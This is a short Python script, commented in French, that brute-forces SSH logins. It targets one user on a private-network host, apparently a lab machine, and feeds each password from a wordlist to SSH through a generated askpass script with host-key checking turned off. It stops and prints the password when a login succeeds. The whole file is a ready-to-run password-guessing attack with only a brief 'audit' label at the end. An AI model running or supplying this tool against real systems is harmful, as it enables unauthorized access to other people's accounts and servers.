import os
import subprocess
import sys
import time

# --- CONFIGURATION ---
TARGET_USER = "osiris"
TARGET_HOST = "192.168.20.20"
PASSWORD_FILE = "pass.txt"
ASKPASS_PATH = "./askpass.sh"

def setup_askpass(password):
    """Crée un script temporaire pour injecter le mot de passe dans SSH"""
    with open(ASKPASS_PATH, 'w') as f:
        f.write(f"#!/bin/sh\necho '{password}'")
    os.chmod(ASKPASS_PATH, 0o700)

def main():
    if not os.path.exists(PASSWORD_FILE):
        print(f"[!] Erreur : {PASSWORD_FILE} introuvable. Créez-le d'abord.")
        return

    with open(PASSWORD_FILE, 'r') as f:
        passwords = [line.strip() for line in f if line.strip()]

    print(f"[*] Début du brute-force sur {TARGET_HOST} ({len(passwords)} mots de passe)...")

    for pwd in passwords:
        print(f"[*] Test de : {pwd} ... ", end='', flush=True)
        
        # Préparation de l'environnement pour SSH_ASKPASS
        setup_askpass(pwd)
        env = os.environ.copy()
        env["SSH_ASKPASS"] = ASKPASS_PATH
        env["DISPLAY"] = ":0" # Requis par SSH_ASKPASS
        env["SSH_ASKPASS_REQUIRE"] = "force"

        # Commande SSH (on essaie de quitter immédiatement après connexion)
        cmd = [
            "ssh", "-o", "StrictHostKeyChecking=no", 
            "-o", "ConnectTimeout=3",
            f"{TARGET_USER}@{TARGET_HOST}", "exit"
        ]

        try:
            # On lance la commande sans terminal interactif pour forcer ASKPASS
            res = subprocess.run(
                cmd, 
                env=env, 
                capture_output=True, 
                text=True,
                stdin=subprocess.DEVNULL
            )
            
            if res.returncode == 0:
                print("\n\n" + "="*40)
                print(f" SUCCESS: Mot de passe trouvé ! -> {pwd}")
                print("="*40)
                break
            else:
                print("Échec.")
        except Exception as e:
            print(f"Erreur système : {e}")
        finally:
            if os.path.exists(ASKPASS_PATH):
                os.remove(ASKPASS_PATH)

    print("\n[*] Audit terminé.")

if __name__ == "__main__":
    main()